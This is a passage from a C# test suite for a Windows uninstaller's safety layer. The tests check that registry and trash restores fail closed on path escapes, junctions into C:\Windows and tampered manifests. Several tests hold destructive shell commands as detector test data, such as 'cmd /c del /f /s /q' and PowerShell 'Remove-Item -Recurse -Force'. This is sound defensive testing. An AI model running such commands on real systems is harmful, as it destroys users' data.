            Assert.Equal(RegistryValueKind.ExpandString, k2.GetValueKind("RawExpand"));
            Assert.Equal(new[] { "a", "", "中文" }, (string[])k2.GetValue("MultiEmpty")!);

            using var sub2 = RegBackupService.OpenKey(key + "\\" + specialSub, writable: false)!;
            Assert.Equal("ok", sub2.GetValue("Key/Val:1"));
        }
        finally
        {
            if (File.Exists(bakFile)) File.Delete(bakFile);
        }
    }

    [Fact]
    public void RegBackup_RestoreFailsClosedOnRelativePathEscapeAndInvalidSnapshot()
    {
        var rootKey = _environment.RegistryRoot + @"\escape_base";
        var escapedKey = rootKey + "_evil";
        var badRelFile = Path.Combine(SafetyGate.SandboxDir, "tests", "bad_rel.regbak.json");
        var badKindFile = Path.Combine(SafetyGate.SandboxDir, "tests", "bad_kind.regbak.json");
        Directory.CreateDirectory(Path.GetDirectoryName(badRelFile)!);

        try
        {
            // 1. RelativePath 缺少前导反斜杠企图逃逸至兄弟键
            File.WriteAllText(badRelFile, $$"""
            {
              "format": 2,
              "rootKey": {{JsonSerializer.Serialize(rootKey)}},
              "keys": [
                { "relativePath": "_evil", "values": [ { "name": "x", "kind": "String", "stringValue": "pwn" } ] }
              ]
            }
            """);
            var r1 = RegBackupService.RestoreBackup(badRelFile, apply: true, allowReal: false);
            Assert.False(r1.Ok);
            Assert.False(RegBackupService.KeyExists(escapedKey));
            AddRegistryView(badRelFile, addMissingRoot: true);
            Assert.False(RegBackupService.RestoreBackup(badRelFile, apply: true, allowReal: false).Ok);
            Assert.False(RegBackupService.KeyExists(escapedKey));
            Assert.False(RegBackupService.KeyExists(rootKey));

            // 2. 非法 Value Kind 必须写前整体失败（Fail-Closed，绝不半截落盘）
            File.WriteAllText(badKindFile, $$"""
            {
              "format": 2,
              "rootKey": {{JsonSerializer.Serialize(rootKey)}},
              "keys": [
                { "relativePath": "", "values": [ { "name": "ok", "kind": "String", "stringValue": "a" } ] },
                { "relativePath": "\\sub", "values": [ { "name": "bad", "kind": "Unknown", "stringValue": "b" } ] }
              ]
            }
            """);
            var r2 = RegBackupService.RestoreBackup(badKindFile, apply: true, allowReal: false);
            Assert.False(r2.Ok);
            Assert.False(RegBackupService.KeyExists(rootKey));
            AddRegistryView(badKindFile);
            Assert.False(RegBackupService.RestoreBackup(badKindFile, apply: true, allowReal: false).Ok);
            Assert.False(RegBackupService.KeyExists(rootKey));
        }
        finally
        {
            if (File.Exists(badRelFile)) File.Delete(badRelFile);
            if (File.Exists(badKindFile)) File.Delete(badKindFile);
        }
    }

    [Fact]
    public void RollbackTrash_RestoreRefusesOverwriteExistingNewFilesAndTamperedBatch()
    {
        var testRoot = Path.Combine(SafetyGate.SandboxDir, "restore_conflict_" + Guid.NewGuid().ToString("N")[..8]);
        var batchDir = Path.Combine(testRoot, "batch");
        var mfPath = Path.Combine(batchDir, "manifest.json");
        var origFile = Path.Combine(testRoot, "user_config.json");
        var origDir = Path.Combine(testRoot, "user_dir");
        var origDirFile = Path.Combine(origDir, "data.txt");

        Directory.CreateDirectory(batchDir);
        Directory.CreateDirectory(origDir);
        try
        {
            File.WriteAllText(origFile, "OLD_V1");
            File.WriteAllText(origDirFile, "OLD_DIR_V1");

            Assert.True(RollbackTrashService.MovePathToTrash(origFile, batchDir, 1, out var savedFile, out _));
            Assert.True(RollbackTrashService.MovePathToTrash(origDir, batchDir, 2, out var savedDir, out _));

            // 模拟用户重装后在原路径写入新数据
            File.WriteAllText(origFile, "NEW_V2_MUST_NOT_BE_OVERWRITTEN");
            Directory.CreateDirectory(origDir);
            File.WriteAllText(origDirFile, "NEW_DIR_V2_MUST_NOT_BE_OVERWRITTEN");

            var mf = new RollbackTrashService.TrashManifest
            {
                Created = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss"),
                TargetName = "ConflictTest",
                TrashDir = batchDir,
                Items = new List<RollbackTrashService.ManifestEntry>
                {
                    new() { Kind = "file", OriginalPath = origFile, SavedPath = savedFile },
                    new() { Kind = "dir", OriginalPath = origDir, SavedPath = savedDir },
                    new() { Kind = "dir", OriginalPath = Path.Combine(testRoot, "self_batch"), SavedPath = batchDir },
                    new() { Kind = "regValue", OriginalPath = $@"HKCU\{_environment.SandboxSubKey}\nullsnap", ValueName = "v", SavedRegValue = null },
                    new() { Kind = "unknownKind", OriginalPath = Path.Combine(testRoot, "x"), SavedPath = savedFile }
                }
            };
            RollbackTrashService.SaveManifest(mfPath, mf);

            // 预演与真实还原均必须拦截冲突、篡改与损坏项，且保留新数据与备份不丢失
            var dry = RollbackTrashService.RestoreBatch(mfPath, apply: false, allowReal: false);
            Assert.False(dry.Ok);
            Assert.Equal(5, dry.Failed);

            var res = RollbackTrashService.RestoreBatch(mfPath, apply: true, allowReal: false);
            Assert.False(res.Ok);
            Assert.Equal(0, res.Restored);
            Assert.Equal(5, res.Failed);
            Assert.Equal("NEW_V2_MUST_NOT_BE_OVERWRITTEN", File.ReadAllText(origFile));
            Assert.Equal("NEW_DIR_V2_MUST_NOT_BE_OVERWRITTEN", File.ReadAllText(origDirFile));
            Assert.True(File.Exists(savedFile));
            Assert.True(Directory.Exists(savedDir));
        }
        finally
        {
            RollbackTrashService.RemoveDirectorySafe(testRoot);
        }
    }

    [Fact]
    public void BcuEngine_CommandParsingDangerousShellAndSilentFlagRules()
    {
        // 含逗号与点号加空格的未加引号路径拆分
        Assert.True(BcuEngineService.ParseUninstallCommand(@"C:\Program Files\Acme v1.0, Inc.\uninstall.exe /S", out var exe1, out var args1));
        Assert.Equal(@"C:\Program Files\Acme v1.0, Inc.\uninstall.exe", exe1);
        Assert.Equal("/S", args1);

        // 裸命令与引号包裹 GUID
        Assert.True(BcuEngineService.ParseUninstallCommand(@"msiexec /I ""{11111111-2222-3333-4444-555555555555}""", out var exe2, out var args2));
        Assert.Equal("msiexec", exe2);
        var msiSilent = BcuEngineService.BuildUninstallArguments(exe2, args2, UninstallerType.Msiexec, silent: true);
        Assert.Contains("/X", msiSilent);
        Assert.Contains("/qn", msiSilent);
        Assert.DoesNotContain("/I", msiSilent);

        // WiX Burn 用 /quiet 而非 /qn
        var burnArgs = BcuEngineService.BuildUninstallArguments(@"C:\ProgramData\Package Cache\{GUID}\vcredist.exe", "/uninstall", UninstallerType.Msiexec, silent: true);
        Assert.Contains("/quiet", burnArgs);
        Assert.DoesNotContain("/qn", burnArgs);

        // NSIS _?= 必须保持在末尾，/S 必须插在 _?= 之前
        var nsisArgs = BcuEngineService.BuildUninstallArguments(@"C:\App\uninstall.exe", @"_?=C:\Program Files\My App", UninstallerType.Nsis, silent: true);
        Assert.StartsWith("/S ", nsisArgs);
        Assert.EndsWith(@"_?=C:\Program Files\My App", nsisArgs);

        // Squirrel 不能把 --some-flag 误判为已有 -s
        var sqArgs = BcuEngineService.BuildUninstallArguments(@"C:\App\Update.exe", "--uninstall --some-flag", UninstallerType.Unknown, silent: true);
        Assert.EndsWith(" -s", sqArgs);

        // 拦截各种变体 cmd /c del/erase/rd/rmdir 粉碎命令
        Assert.True(BcuEngineService.IsDangerousShellDelete("cmd", "/c del /f /s /q C:\\App"));
        Assert.True(BcuEngineService.IsDangerousShellDelete("cmd.exe", "/c\"rd /s /q C:\\App\""));
        Assert.True(BcuEngineService.IsDangerousShellDelete(@"C:\Windows\System32\cmd.exe", "/c rd/s/q C:\\App"));
        Assert.True(BcuEngineService.IsDangerousShellDelete("cmd", "/c echo hi &erase C:\\App\\a.txt"));
        Assert.False(BcuEngineService.IsDangerousShellDelete("cmd.exe", "/c echo hello"));
    }

    [Fact]
    public async Task BcuEngine_ProtectsStillInstalledAppInScanByNameAndRejectsStaleCleanAndExternalRestore()
    {
        var freshEngine = new BcuEngineService();
        var apps = await freshEngine.ListAppsAsync(forceRefresh: true);
        var installed = apps.FirstOrDefault(a =>
            !string.IsNullOrWhiteSpace(a.Name) &&
            !string.IsNullOrWhiteSpace(a.InstallLocation) &&
            Directory.Exists(a.InstallLocation));
        Assert.NotNull(installed);

        // 模拟 CLI 冷启动（新引擎实例未先调用 ListAppsAsync）直接按名称扫描一个仍在装的程序
        var coldEngine = new BcuEngineService();
        var junkByName = await coldEngine.ScanJunkByNameAsync(installed!.Name);
        Assert.DoesNotContain(junkByName, j => j.DefaultChecked);

        // 若存在非注册表型 Store/Steam 应用，点“仅深度扫残留”也绝不可默认勾选或开放其活动安装目录
        var nonRegApp = apps.FirstOrDefault(a =>
            string.IsNullOrWhiteSpace(a.RegistryPath) &&
            !string.IsNullOrWhiteSpace(a.InstallLocation) &&
            Directory.Exists(a.InstallLocation));
        if (nonRegApp != null)
        {
            var nonRegJunk = await freshEngine.ScanJunkByAppIdsAsync(new[] { nonRegApp.Id });
            Assert.DoesNotContain(nonRegJunk, j => j.DefaultChecked);
            var nonRegDir = SafetyGate.CanonicalizePath(nonRegApp.InstallLocation);
            Assert.DoesNotContain(nonRegJunk, j =>
                j.SafetyAllowed &&
                j.Kind is "dir" or "file" &&
                SafetyGate.PathHasPrefix(SafetyGate.CanonicalizePath(j.Path), nonRegDir));
        }

        // 过期/不存在的 junkId 必须显式返回失败，不得静默 Ok=true
        var staleClean = await freshEngine.CleanJunkAsync(new[] { "junk_nonexistent_id" }, "StaleTest", allowReal: false);
        Assert.False(staleClean.Ok);
        Assert.Equal(1, staleClean.Failed);

        // RestoreRecoveryAsync 必须拦截位于回收站/备份目录之外的任意路径
        var externalFile = Path.Combine(SafetyGate.SandboxDir, "external_fake.regbak.json");
        var restoreBlocked = await freshEngine.RestoreRecoveryAsync(externalFile, "regBackup", apply: false, allowReal: true);
        Assert.False(restoreBlocked.Ok);
        Assert.False(restoreBlocked.Busy);
    }

    [Fact]
    public void JobProcessRunner_RespectsPreCancellationAndReportsChildWaitTimeout()
    {
        using var cancelledCts = new CancellationTokenSource();
        cancelledCts.Cancel();
        var preCancelled = JobProcessRunner.RunAndWaitTree("cmd.exe", "/c echo hi", TimeSpan.FromSeconds(5), allowElevation: false, cancellationToken: cancelledCts.Token);
        Assert.False(preCancelled.Launched);
        Assert.True(preCancelled.Cancelled);

        // 父进程立即退出但 Job 内仍有存活非浏览器子进程超时：必须明确返回 TimedOut=true, Completed=false
        var res = JobProcessRunner.RunAndWaitTree(
            Path.Combine(Environment.SystemDirectory, "cmd.exe"),
            $"/d /c start \"\" /b \"{Path.Combine(Environment.SystemDirectory, "ping.exe")}\" -n 4 127.0.0.1 >nul",
            TimeSpan.FromMilliseconds(500),
            allowElevation: false);
        Assert.True(res.Launched);
        Assert.True(res.TimedOut);
        Assert.False(res.Completed);
    }

    [Fact]
    public void RollbackTrash_RestoreBlocksLeafJunctionEscapeAndRegKeyRootMismatch()
    {
        var testRoot = Path.Combine(SafetyGate.SandboxDir, "leaf_junc_restore_" + Guid.NewGuid().ToString("N")[..8]);
        var batchDir = Path.Combine(testRoot, "batch");
        var savedDir = Path.Combine(batchDir, "1_payload");
        var regBakFile = Path.Combine(batchDir, "reg-2.regbak.json");
        var mfPath = Path.Combine(batchDir, "manifest.json");
        var targetLink = Path.Combine(testRoot, "target_link");
        var mismatchedReg = _environment.RegistryRoot + @"\mismatch_actual";
        var claimedReg = _environment.RegistryRoot + @"\claimed_other";

        Directory.CreateDirectory(savedDir);
        File.WriteAllText(Path.Combine(savedDir, "evil.txt"), "payload");
        try
        {
            // 预演保留原始 Windows 叶联接点。执行阶段使用夹具内的沙箱外真实目录。
            var psi = JunctionCommand(targetLink, @"C:\Windows");
            using (var p = System.Diagnostics.Process.Start(psi)!)
            {
                p.WaitForExit(5000);
                Assert.Equal(0, p.ExitCode);
            }

            // reg-2.regbak.json 里的 RootKey 与 manifest.json 声明的 OriginalPath 不一致
            File.WriteAllText(regBakFile, $$"""
            {
              "format": 2,
              "rootKey": {{JsonSerializer.Serialize(mismatchedReg)}},
              "keys": [
                { "relativePath": "", "values": [ { "name": "k", "kind": "String", "stringValue": "v" } ] }
              ]
            }
            """);

            var mf = new RollbackTrashService.TrashManifest
            {
                Created = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss"),
                TargetName = "TamperLeafAndReg",
                TrashDir = batchDir,
                Items = new List<RollbackTrashService.ManifestEntry>
                {
                    new() { Kind = "dir", OriginalPath = targetLink, SavedPath = savedDir },
                    new() { Kind = "regKey", OriginalPath = claimedReg, SavedPath = regBakFile }
                }
            };
            RollbackTrashService.SaveManifest(mfPath, mf);

            var dry = RollbackTrashService.RestoreBatch(mfPath, apply: false, allowReal: false);
            Assert.False(dry.Ok);
            Assert.Equal(0, dry.Restored);
            Assert.Equal(2, dry.Failed);
            Directory.Delete(targetLink, recursive: false);
            var outside = Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), "Windows")).FullName;
            using var link = System.Diagnostics.Process.Start(JunctionCommand(targetLink, outside))!;
            Assert.True(link.WaitForExit(5000));
            Assert.Equal(0, link.ExitCode);
            var res = RollbackTrashService.RestoreBatch(mfPath, apply: true, allowReal: false);
            Assert.False(res.Ok);
            Assert.Equal(0, res.Restored);
            Assert.Equal(2, res.Failed);
            Assert.False(RegBackupService.KeyExists(mismatchedReg));
            Assert.False(RegBackupService.KeyExists(claimedReg));
            Assert.Empty(Directory.EnumerateFileSystemEntries(outside));
            Assert.True(SafetyGate.IsReparsePoint(targetLink));

            AddRegistryView(regBakFile);
            Assert.Equal(mismatchedReg, RegBackupService.ReadBackupFile(regBakFile)!.RootKey);
            RollbackTrashService.SaveManifest(mfPath, mf);
            var mismatch = RollbackTrashService.RestoreBatch(mfPath, apply: true, allowReal: false);
            Assert.False(mismatch.Ok);
            Assert.Equal(0, mismatch.Restored);
            Assert.Equal(2, mismatch.Failed);
            Assert.False(RegBackupService.KeyExists(mismatchedReg));
            Assert.False(RegBackupService.KeyExists(claimedReg));
            Assert.Empty(Directory.EnumerateFileSystemEntries(outside));
            Assert.True(SafetyGate.IsReparsePoint(targetLink));
        }
        finally
        {
            UnlinkJunctions(targetLink);
            Directory.Delete(testRoot, recursive: true);
        }
    }

    [Fact]
    public void SafetyGate_BlocksClassesSubtreeValuesOtherUserSidsOtherUserProfilesAndWowEdgeCase()
    {
        // 关键文件关联子树（exefile / .exe / batfile / lnkfile 等）的子键与默认值均必须被永久拦截
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCR\exefile\shell", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCR\exefile\shell\open\command", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Classes\exefile\shell\open\command", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Classes\batfile\shell\open\command", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryValue(@"HKCR\exefile\shell\open\command", "", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryValue(@"HKLM\SOFTWARE\Classes\.exe", "", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryValue(@"HKLM\SOFTWARE\Classes\Directory", "", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryValue(@"HKLM\SOFTWARE\RegisteredApplications", "", true).Allowed);

        // 其他用户 SID（非当前登录用户）同样适用全部 HKCU 红线与 Classes 红线
        const string otherSid = "S-1-5-21-111111111-222222222-333333333-1099";
        Assert.False(SafetyGate.CheckRegistryKey($@"HKEY_USERS\{otherSid}\Software", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey($@"HKEY_USERS\{otherSid}\Environment", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey($@"HKEY_USERS\{otherSid}\Control Panel\Desktop", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey($@"HKEY_USERS\{otherSid}\Software\Microsoft\Windows NT\CurrentVersion", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey($@"HKEY_USERS\{otherSid}_Classes\exefile\shell\open\command", true).Allowed);

        // Wow6432Node 32/64 视图对齐（容器键与 Classes 子树均拦截，且不误伤无关前缀键）
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Classes\Wow6432Node\exefile\shell\open\command", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCU\SOFTWARE\Wow6432Node\Classes\exefile\shell\open\command", true).Allowed);
        Assert.True(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Wow6432NodeFoo\MyIndependentApp", true).Allowed);

        // 任意用户配置目录（含 Default 与跨账户提权时的其他用户目录）必须受保护
        Assert.False(SafetyGate.CheckPath(@"C:\Users\Default", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\Users\OtherUser", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\Users\OtherUser\Documents", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\Users\OtherUser\AppData\Local", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\Users\OtherUser\AppData\Roaming\Microsoft\Windows\Start Menu\Programs", true).Allowed);
        // 其他用户的具体应用子目录在 allowReal=true 时仍可清理
        Assert.True(SafetyGate.CheckPath(@"C:\Users\OtherUser\AppData\Local\SomeUninstalledApp", true).Allowed);

        // Windows 保留设备名清洗防写入失败或句柄异常
        Assert.NotEqual("CON", CorePaths.SanitizeFileName("CON"), StringComparer.OrdinalIgnoreCase);
        Assert.NotEqual("NUL", CorePaths.SanitizeFileName("NUL"), StringComparer.OrdinalIgnoreCase);
        Assert.NotEqual("COM1", CorePaths.SanitizeFileName("COM1"), StringComparer.OrdinalIgnoreCase);
    }

    [Fact]
    public void SafetyGate_BlocksLongPathOver260CharsThroughAncestorJunctionToWindows()
    {
        var baseRoot = Path.Combine(SafetyGate.SandboxDir, "lp_" + Guid.NewGuid().ToString("N")[..8]);
        // 构造超过 MAX_PATH (260) 的祖先目录链，再在深处挂接指向 C:\Windows\System32 的联接点
        var deepParent = baseRoot;
        while (deepParent.Length < 255)
            deepParent = Path.Combine(deepParent, "segment_padding_1234567890_abcdef");

        var juncPath = Path.Combine(deepParent, "win_sys32_link");
        Directory.CreateDirectory(deepParent);
        try
        {
            var psi = JunctionCommand(juncPath, @"C:\Windows\System32");
            using (var p = System.Diagnostics.Process.Start(psi)!)
            {
                p.WaitForExit(5000);
                Assert.Equal(0, p.ExitCode);
            }

            var longTarget = Path.Combine(juncPath, "drivers", "etc", "hosts");
            Assert.True(longTarget.Length > 260, $"Expected >260 chars, got {longTarget.Length}");

            // 即使路径超过 260 字符且联接点位于深层祖先，SafetyGate 仍必须通过 \\?\ 扩展句柄解析并永久拦截！
            Assert.False(SafetyGate.CheckPath(longTarget, allowReal: true).Allowed);
            Assert.False(SafetyGate.CheckPath(longTarget, allowReal: false).Allowed);
        }
        finally
        {
            UnlinkJunctions(juncPath);
            Directory.Delete(baseRoot, recursive: true);
        }
    }

    [Fact]
    public void RollbackTrash_SameVolumeLockedFileLeavesDirectoryCompletelyIntact()
    {
        var testRoot = Path.Combine(SafetyGate.SandboxDir, "locked_samevol_" + Guid.NewGuid().ToString("N")[..8]);
        var appDir = Path.Combine(testRoot, "LiveApp");
        var trashDir = Path.Combine(testRoot, "trash_batch");
        var unlockedFile = Path.Combine(appDir, "keep_me.dat");
        var lockedFile = Path.Combine(appDir, "running.exe");

        Directory.CreateDirectory(appDir);
        Directory.CreateDirectory(trashDir);
        File.WriteAllText(unlockedFile, "MUST_SURVIVE_INTACT");
        File.WriteAllText(lockedFile, "RUNNING_IMAGE");

        try
        {
            // 模拟正在运行的 Windows EXE：允许只读共享（可被 File.Copy 读），但阻止重命名/删除
            using (new FileStream(lockedFile, FileMode.Open, FileAccess.Read, FileShare.Read))
            {
                var moved = RollbackTrashService.MovePathToTrash(appDir, trashDir, 1, out var saved, out _, allowReal: false);
                Assert.False(moved);
                Assert.Equal(string.Empty, saved);
                // 同盘原子移动失败后绝不可退回复制+删除半毁原目录！
                Assert.True(File.Exists(unlockedFile), "Unlocked sibling file must remain completely untouched!");
                Assert.Equal("MUST_SURVIVE_INTACT", File.ReadAllText(unlockedFile));
                Assert.True(File.Exists(lockedFile));
            }
        }
        finally
        {
            RollbackTrashService.RemoveDirectorySafe(testRoot);
        }
    }

    [Fact]
    public void RegBackupAndTrash_FailsClosedOnCorruptedSnapshotsInvalidViewEmptyKeysAndMismatchedRegValue()
    {
        var testRoot = Path.Combine(SafetyGate.SandboxDir, "failclosed_snap_" + Guid.NewGuid().ToString("N")[..8]);
        var batchDir = Path.Combine(testRoot, "batch");
        Directory.CreateDirectory(batchDir);

        var emptyKeysFile = Path.Combine(testRoot, "empty_keys.regbak.json");
        var badViewFile = Path.Combine(testRoot, "bad_view.regbak.json");
        var nullPayloadFile = Path.Combine(testRoot, "null_payload.regbak.json");
        var mfPath = Path.Combine(batchDir, "manifest.json");
        var regTarget = _environment.RegistryRoot + @"\failclosed_snap_target";

        try
        {
            File.WriteAllText(emptyKeysFile, $$"""
            { "format": 2, "rootKey": {{JsonSerializer.Serialize(regTarget)}}, "keys": [] }
            """);
            Assert.False(RegBackupService.RestoreBackup(emptyKeysFile, apply: true, allowReal: false).Ok);
            AddRegistryView(emptyKeysFile);
            Assert.False(RegBackupService.RestoreBackup(emptyKeysFile, apply: true, allowReal: false).Ok);

            File.WriteAllText(badViewFile, $$"""
            {
              "format": 2,
              "rootKey": {{JsonSerializer.Serialize(regTarget)}},
              "view": "Registry999",
              "keys": [ { "relativePath": "", "values": [] } ]
            }
            """);
            Assert.False(RegBackupService.RestoreBackup(badViewFile, apply: true, allowReal: false).Ok);

            File.WriteAllText(nullPayloadFile, $$"""
            {
              "format": 2,
              "rootKey": {{JsonSerializer.Serialize(regTarget)}},
              "keys": [ { "relativePath": "", "values": [ { "name": "s", "kind": "String", "stringValue": null } ] } ]
            }
            """);
            Assert.False(RegBackupService.RestoreBackup(nullPayloadFile, apply: true, allowReal: false).Ok);
            Assert.False(RegBackupService.KeyExists(regTarget));
            AddRegistryView(nullPayloadFile);
            Assert.False(RegBackupService.RestoreBackup(nullPayloadFile, apply: true, allowReal: false).Ok);
            Assert.False(RegBackupService.KeyExists(regTarget));

            // manifest 中 regValue 的 ValueName 与 SavedRegValue.Name 不一致或负载为空：预演与真实还原均须失败
            var mf = new RollbackTrashService.TrashManifest
            {
                Created = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss"),
                TargetName = "BadRegValTest",
                TrashDir = batchDir,
                Items = new List<RollbackTrashService.ManifestEntry>
                {
                    new()
                    {
                        Kind = "regValue",
                        OriginalPath = regTarget,
                        ValueName = "ExpectedName",
                        SavedRegValue = new RegBackupService.RegValueSnapshot { Name = "DifferentName", Kind = "String", StringValue = "x" }
                    },
                    new()
                    {
                        Kind = "regValue",
                        OriginalPath = regTarget,
                        ValueName = "NullBin",
                        SavedRegValue = new RegBackupService.RegValueSnapshot { Name = "NullBin", Kind = "Binary", Base64Value = null }
                    }
                }
            };
            RollbackTrashService.SaveManifest(mfPath, mf);

            var dry = RollbackTrashService.RestoreBatch(mfPath, apply: false, allowReal: false);
            Assert.False(dry.Ok);
            Assert.Equal(2, dry.Failed);
            var applyRes = RollbackTrashService.RestoreBatch(mfPath, apply: true, allowReal: false);
            Assert.False(applyRes.Ok);
            Assert.Equal(2, applyRes.Failed);
            Assert.False(RegBackupService.KeyExists(regTarget));
        }
        finally
        {
            RollbackTrashService.RemoveDirectorySafe(testRoot);
        }
    }

    [Fact]
    public void BcuEngine_BlocksPowerShellDeleteAndClassifiesSystemComponentsAsCritical()
    {
        // PowerShell 破坏性删除命令必须被识别拦截，同时放行正规 Scoop 脚本
        Assert.True(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -Command ""Remove-Item -Recurse -Force C:\App"""));
        Assert.True(BcuEngineService.IsDangerousShellDelete("pwsh", @"-c ""rm -r -fo 'C:\App'"""));
        Assert.True(BcuEngineService.IsDangerousShellDelete(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", @"-c ri C:\App"));
        Assert.False(BcuEngineService.IsDangerousShellDelete("powershell.exe", @"-NoProfile -ex unrestricted ""C:\Users\me\scoop\shims\scoop.ps1"" uninstall jq"));

        // 带 .exe 裸系统命令解析
        Assert.True(BcuEngineService.ParseUninstallCommand(@"msiexec.exe /I {11111111-2222-3333-4444-555555555555}", out var msiExe, out var msiArgs));
        Assert.Equal("msiexec.exe", msiExe);
        Assert.Contains("{11111111-2222-3333-4444-555555555555}", msiArgs);

        // SystemComponent 与 Windows\SystemApps 必须被判为 critical（禁止静默卸载且强制风险确认）
        var (sysLvl, _) = BcuEngineService.ClassifyAppRisk(new ApplicationUninstallerEntry
        {
            DisplayName = "StartMenuExperienceHost",
            SystemComponent = true,
            IsProtected = false
        });
        var (winAppLvl, _) = BcuEngineService.ClassifyAppRisk(new ApplicationUninstallerEntry
        {
            DisplayName = "Windows Shell App",
            InstallLocation = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), "SystemApps", "Microsoft.Windows.Search"),
            SystemComponent = false,
            IsProtected = false
        });
        Assert.Equal("critical", sysLvl);
        Assert.Equal("critical", winAppLvl);
    }

    [Fact]
    public void BcuEngine_PruneNestedSelectionsDeduplicatesAndDoesNotSwallowUnderBlockedParent()
    {
        var sb = SafetyGate.SandboxDir;
        var appRoot = Path.Combine(sb, "prune_app");
        var appSub = Path.Combine(appRoot, "sub");
        var appFile = Path.Combine(appSub, "data.bin");
        var sibling = Path.Combine(sb, "prune_app_sibling");

        static JunkItemDto MakeJunk(string id, string kind, string path, bool safetyAllowed, string valueName = "") => new()
        {
            Id = id,
            Kind = kind,
            KindLabel = kind,
            Path = path,
            ValueName = valueName,
            Confidence = "Good",
            ConfidenceLabel = "高",
            SafetyAllowed = safetyAllowed
        };

        var items = new List<(string Id, JunkItemDto Dto, UninstallTools.Junk.Containers.IJunkResult? Raw)>
        {
            // 故意乱序输入（子项在前、父项在后），验证排序与归并逻辑
            ("child_file", MakeJunk("child_file", "file", appFile, true), null),
            ("child_dir", MakeJunk("child_dir", "dir", appSub, true), null),
            ("dup_parent", MakeJunk("dup_parent", "dir", appRoot + "\\", true), null),
            ("parent_dir", MakeJunk("parent_dir", "dir", appRoot, true), null),
            ("sibling_dir", MakeJunk("sibling_dir", "dir", sibling, true), null),

            // 父目录 SafetyAllowed=false 时绝不可吞掉其下合法子项
            ("blocked_parent", MakeJunk("blocked_parent", "dir", @"C:\Users\DemoUser\AppData\Local", false), null),
            ("allowed_child", MakeJunk("allowed_child", "dir", @"C:\Users\DemoUser\AppData\Local\OldUninstalledApp", true), null),
            ("allowed_grandchild", MakeJunk("allowed_grandchild", "file", @"C:\Users\DemoUser\AppData\Local\OldUninstalledApp\cache.dat", true), null),

            // 注册表：短别名子键归入完整父键、且被拦截父键不吞掉合法子键
            ("blocked_reg", MakeJunk("blocked_reg", "regKey", @"HKEY_CURRENT_USER\Software", false), null),
            ("allowed_reg", MakeJunk("allowed_reg", "regKey", @"HKEY_CURRENT_USER\Software\OldUninstalledApp", true), null),
            ("sub_reg_alias", MakeJunk("sub_reg_alias", "regKey", @"HKCU\Software\OldUninstalledApp\Sub", true), null),
            ("sub_reg_val", MakeJunk("sub_reg_val", "regValue", @"HKCU\Software\OldUninstalledApp\Sub", true, "Token"), null)
        };

        var pruned = BcuEngineService.PruneNestedSelections(items);

        // 应保留 6 个顶层项：parent_dir（或 dup_parent 之一）、sibling_dir、blocked_parent、allowed_child、blocked_reg、allowed_reg
        Assert.Equal(6, pruned.Count);

        var keptRoot = pruned.Single(x => SafetyGate.CanonicalizePath(x.Dto.Path).Equals(SafetyGate.CanonicalizePath(appRoot), StringComparison.OrdinalIgnoreCase));
        Assert.Equal(3, keptRoot.CoveredChildIds.Count);
        Assert.Contains("child_dir", keptRoot.CoveredChildIds);
        Assert.Contains("child_file", keptRoot.CoveredChildIds);
        Assert.Contains(keptRoot.Id == "parent_dir" ? "dup_parent" : "parent_dir", keptRoot.CoveredChildIds);

        var keptSibling = pruned.Single(x => x.Id == "sibling_dir");
        Assert.Empty(keptSibling.CoveredChildIds);

        var keptBlockedDir = pruned.Single(x => x.Id == "blocked_parent");
        Assert.Empty(keptBlockedDir.CoveredChildIds);

        var keptAllowedChild = pruned.Single(x => x.Id == "allowed_child");
        Assert.Single(keptAllowedChild.CoveredChildIds);
        Assert.Contains("allowed_grandchild", keptAllowedChild.CoveredChildIds);

        var keptBlockedReg = pruned.Single(x => x.Id == "blocked_reg");
        Assert.Empty(keptBlockedReg.CoveredChildIds);

        var keptAllowedReg = pruned.Single(x => x.Id == "allowed_reg");
        Assert.Equal(2, keptAllowedReg.CoveredChildIds.Count);
        Assert.Contains("sub_reg_alias", keptAllowedReg.CoveredChildIds);
        Assert.Contains("sub_reg_val", keptAllowedReg.CoveredChildIds);

        // 同一规范路径若同时存在 SafetyAllowed=true 与 SafetyAllowed=false，必须按 Fail-Closed 保留拦截态且不吞并子项；
        // 多个无法规范化的空/非法路径不得互相误碰撞去重
        var conflictParent = Path.Combine(sb, "conflict_parent");
        var conflictChild = Path.Combine(conflictParent, "child.txt");
        var edgeItems = new List<(string Id, JunkItemDto Dto, UninstallTools.Junk.Containers.IJunkResult? Raw)>
        {
            ("dup_allow", MakeJunk("dup_allow", "dir", conflictParent, true), null),
            ("dup_block", MakeJunk("dup_block", "dir", conflictParent + "\\", false), null),
            ("conflict_child", MakeJunk("conflict_child", "file", conflictChild, true), null),
            ("bad_path_1", MakeJunk("bad_path_1", "file", "bad\0path1", false), null),
            ("bad_path_2", MakeJunk("bad_path_2", "file", "bad\0path2", false), null)
        };
        var edgePruned = BcuEngineService.PruneNestedSelections(edgeItems);
        Assert.Equal(4, edgePruned.Count);
